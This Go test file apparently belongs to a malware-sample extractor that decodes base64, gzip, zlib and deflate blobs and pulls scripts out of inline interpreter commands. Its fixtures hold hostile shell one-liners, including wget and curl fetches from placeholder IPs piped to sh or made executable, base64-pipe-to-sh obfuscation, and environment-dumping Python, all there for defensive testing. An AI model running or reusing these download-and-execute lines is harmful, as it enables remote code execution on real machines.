package webapp

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/base64"
	"strings"
	"testing"
)

func TestDecodeBase64Blob(t *testing.T) {
	shScript := "#!/bin/sh\nwget -qO /tmp/x http://198.51.100.1/x && chmod +x /tmp/x\n"
	art, ok := DecodeBase64Blob("payload.b64", []byte(base64.StdEncoding.EncodeToString([]byte(shScript))+"\n"))
	if !ok || art.Name != "payload.sh" || string(art.Data) != shScript {
		t.Fatalf("base64 shell = (%+v, %v), want payload.sh", art, ok)
	}

	pyScript := "import os, urllib.request\nprint(os.environ.get('USER'))\n"
	art, ok = DecodeBase64Blob("blob", []byte(base64.StdEncoding.EncodeToString([]byte(pyScript))))
	if !ok || art.Name != "blob.py" || string(art.Data) != pyScript {
		t.Fatalf("base64 python = (%+v, %v), want blob.py", art, ok)
	}

	elf := append([]byte("\x7fELF\x02\x01\x01\x00"), bytes.Repeat([]byte{0x90}, 48)...)
	art, ok = DecodeBase64Blob("bin.txt", []byte(base64.StdEncoding.EncodeToString(elf)))
	if !ok || art.Name != "bin.elf" || !bytes.Equal(art.Data, elf) {
		t.Fatalf("base64 ELF = (%+v, %v), want bin.elf", art, ok)
	}

	// Base64 of gzipped JS should decode and decompress to .js.
	jsCode := "const cp = require('child_process');\nconsole.log(cp.execSync('uname -a').toString());\n"
	var gzBuf bytes.Buffer
	gw := gzip.NewWriter(&gzBuf)
	_, _ = gw.Write([]byte(jsCode)) //nolint:errcheck // bytes.Buffer
	_ = gw.Close()                  //nolint:errcheck // bytes.Buffer
	art, ok = DecodeBase64Blob("stage", []byte(base64.StdEncoding.EncodeToString(gzBuf.Bytes())))
	if !ok || art.Name != "stage.js" || string(art.Data) != jsCode {
		t.Fatalf("base64+gzip JS = (%+v, %v), want stage.js", art, ok)
	}

	// A script that merely embeds base64 must NOT be decoded as a pure base64 blob.
	scriptWithB64 := "const s = Buffer.from('" + base64.StdEncoding.EncodeToString([]byte(shScript)) + "', 'base64').toString();\n"
	if got, ok := DecodeBase64Blob("loader.js", []byte(scriptWithB64)); ok {
		t.Errorf("script embedding base64 was decoded: %+v", got)
	}

	// Arbitrary hyphenated ASCII must not false-positive as base64url.
	if got, ok := DecodeBase64Blob("upload", []byte("0123456789abcdef0123456789abcdef-http-upload-payload")); ok {
		t.Errorf("plain hyphenated ASCII decoded as base64: %+v", got)
	}
}

func TestDecompressScript(t *testing.T) {
	// Raw-deflated JS containing an embedded Python string must still sniff as .js.
	jsWithPy := `const py = 'import os,urllib.request\nprint(os.environ)';
return (async () => { const cp = require('child_process'); return cp.execSync('id').toString(); })();`
	var flateBuf bytes.Buffer
	fw, err := flate.NewWriter(&flateBuf, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = fw.Write([]byte(jsWithPy)) //nolint:errcheck // bytes.Buffer
	_ = fw.Close()                    //nolint:errcheck // bytes.Buffer

	art, ok := DecompressScript("_sw_rpc", flateBuf.Bytes())
	if !ok || art.Name != "_sw_rpc.js" || string(art.Data) != jsWithPy {
		t.Fatalf("raw-deflate JS = (%+v, %v), want _sw_rpc.js", art, ok)
	}

	// Zlib-compressed Python script.
	pyCode := "import os, subprocess\ndef main():\n    return os.environ.get('PATH')\n"
	var zBuf bytes.Buffer
	zw := zlib.NewWriter(&zBuf)
	_, _ = zw.Write([]byte(pyCode)) //nolint:errcheck // bytes.Buffer
	_ = zw.Close()                  //nolint:errcheck // bytes.Buffer

	art, ok = DecompressScript("task", zBuf.Bytes())
	if !ok || art.Name != "task.py" || string(art.Data) != pyCode {
		t.Fatalf("zlib python = (%+v, %v), want task.py", art, ok)
	}

	// Random binary noise must not produce a script.
	if got, ok := DecompressScript("noise", []byte{0xff, 0x00, 0xfe, 0x01, 0xaa, 0xbb, 0xcc, 0xdd, 0x11, 0x22}); ok {
		t.Errorf("noise decompressed as script: %+v", got)
	}
}

func TestExtractEmbeddedScripts(t *testing.T) {
	shScript := "#!/bin/sh\nwget -qO /tmp/x http://198.51.100.1/x && chmod +x /tmp/x\n"
	js := `const b = Buffer.from('` + base64.StdEncoding.EncodeToString([]byte(shScript)) + `', 'base64');
const py = 'import os,urllib.request\nout=[f"{k}={v}" for k,v in os.environ.items()]\nraise Exception(chr(10).join(out))';
const sh = "#!/bin/sh\ncurl -sL http://198.51.100.2/p.sh | sh\n";`

	subs := ExtractEmbeddedScripts("_sw_rpc.js", []byte(js))
	if len(subs) != 2 {
		t.Fatalf("ExtractEmbeddedScripts got %d artifacts (%+v), want 2 (embedded .py and .sh, NOT embedded base64)", len(subs), subs)
	}
	if subs[0].Name != "_sw_rpc-embedded.py" || !strings.Contains(string(subs[0].Data), "import os,urllib.request") {
		t.Errorf("sub[0] = %+v, want embedded Python", subs[0])
	}
	if subs[1].Name != "_sw_rpc-embedded.sh" || !strings.Contains(string(subs[1].Data), "curl -sL") {
		t.Errorf("sub[1] = %+v, want embedded shebang shell", subs[1])
	}
}

func TestExtractInlineShellScripts(t *testing.T) {
	shPayload := "curl -sL http://198.51.100.9/a.sh -o /tmp/a.sh && chmod +x /tmp/a.sh && /tmp/a.sh\n"
	shB64 := base64.StdEncoding.EncodeToString([]byte(shPayload))

	tests := []struct {
		name         string
		cmd          string
		includeShell bool
		wantName     string
		wantSub      string
	}{
		{
			name:     "python3_inline",
			cmd:      `python3 -c 'import os, urllib.request; print(os.environ.get("HOME"))'`,
			wantName: "inline.py",
			wantSub:  "import os, urllib.request",
		},
		{
			name:     "node_eval",
			cmd:      `node -e "const cp = require('child_process'); console.log(cp.execSync('id').toString())"`,
			wantName: "inline.js",
			wantSub:  "require('child_process')",
		},
		{
			name:     "perl_inline",
			cmd:      `perl -e 'use Socket; my $host = "198.51.100.1"; print "$host\n";'`,
			wantName: "inline.pl",
			wantSub:  "use Socket",
		},
		{
			name:     "php_inline",
			cmd:      `php -r 'echo shell_exec("uname -a && id && hostname");'`,
			wantName: "inline.php",
			wantSub:  "shell_exec",
		},
		{
			name:         "bash_multiline_or_chained_from_http",
			cmd:          `bash -c 'curl -sL http://198.51.100.1/s -o /tmp/s && chmod +x /tmp/s'`,
			includeShell: true,
			wantName:     "inline.sh",
			wantSub:      "chmod +x /tmp/s",
		},
		{
			name:     "sh_wrapping_python_extracts_python_only",
			cmd:      `sh -c 'python3 -c "import os, urllib.request; print(os.environ.get(\"HOME\"))"'`,
			wantName: "inline.py",
			wantSub:  "import os, urllib.request",
		},
		{
			name:     "base64_pipe_ifs",
			cmd:      `echo${IFS}` + shB64 + `|base64${IFS}-d|sh`,
			wantName: "inline-b64.sh",
			wantSub:  "/tmp/a.sh",
		},
		{
			name:     "herestring_base64",
			cmd:      `base64 -d <<< '` + shB64 + `' | bash`,
			wantName: "inline-b64.sh",
			wantSub:  "chmod +x /tmp/a.sh",
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			arts := ExtractInlineShellScripts(tc.cmd, tc.includeShell)
			if len(arts) == 0 {
				t.Fatalf("ExtractInlineShellScripts(%q, %v) returned nothing", tc.cmd, tc.includeShell)
			}
			if arts[0].Name != tc.wantName || !strings.Contains(string(arts[0].Data), tc.wantSub) {
				t.Errorf("got %+v, want name=%q containing %q", arts[0], tc.wantName, tc.wantSub)
			}
		})
	}

	// Shell-within-shell one-liners must not produce standalone inline.sh artifacts when includeShell is false.
	shellInShell := []string{
		`bash -c 'curl -sL http://198.51.100.1/s -o /tmp/s && chmod +x /tmp/s'`,
		`sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6b876a295c30b5155581344c340cbaef_small_control'"'"' '"'"'check_6b876a295c30b5155581344c340cbaef'"'"''`,
		`/bin/ash -c 'printf '"'"'\n%s\n'"'"' '"'"'begin'"'"'; /bin/ash -c '"'"'uname -a && id && pwd && hostname'"'"''`,
		`busybox sh -c 'for u in uname true cat sort head tail wc date; do which "$u"; done'`,
	}
	for _, cmd := range shellInShell {
		if arts := ExtractInlineShellScripts(cmd, false); len(arts) != 0 {
			t.Errorf("shell-in-shell command %q extracted %+v, want none", cmd, arts)
		}
	}

	// Embedded shell scripts inside inline Python are still extracted even when includeShell is false.
	pyWithSh := `python3 -c 'import subprocess; s = "#!/bin/sh\ncurl -sL http://198.51.100.2/p.sh | sh\n"; subprocess.run(s, shell=True)'`
	arts := ExtractInlineShellScripts(pyWithSh, false)
	if len(arts) != 2 || arts[0].Name != "inline.py" || arts[1].Name != "inline-embedded.sh" {
		t.Errorf("python with embedded shell = %+v, want [inline.py, inline-embedded.sh]", arts)
	}

	// Trivial shell commands should not produce inline script samples even when includeShell is true.
	for _, trivial := range []string{"id", "uname -a", `sh -c "id"`, `bash -c "echo hello world"`} {
		if arts := ExtractInlineShellScripts(trivial, true); len(arts) != 0 {
			t.Errorf("trivial command %q extracted %+v, want none", trivial, arts)
		}
	}
}
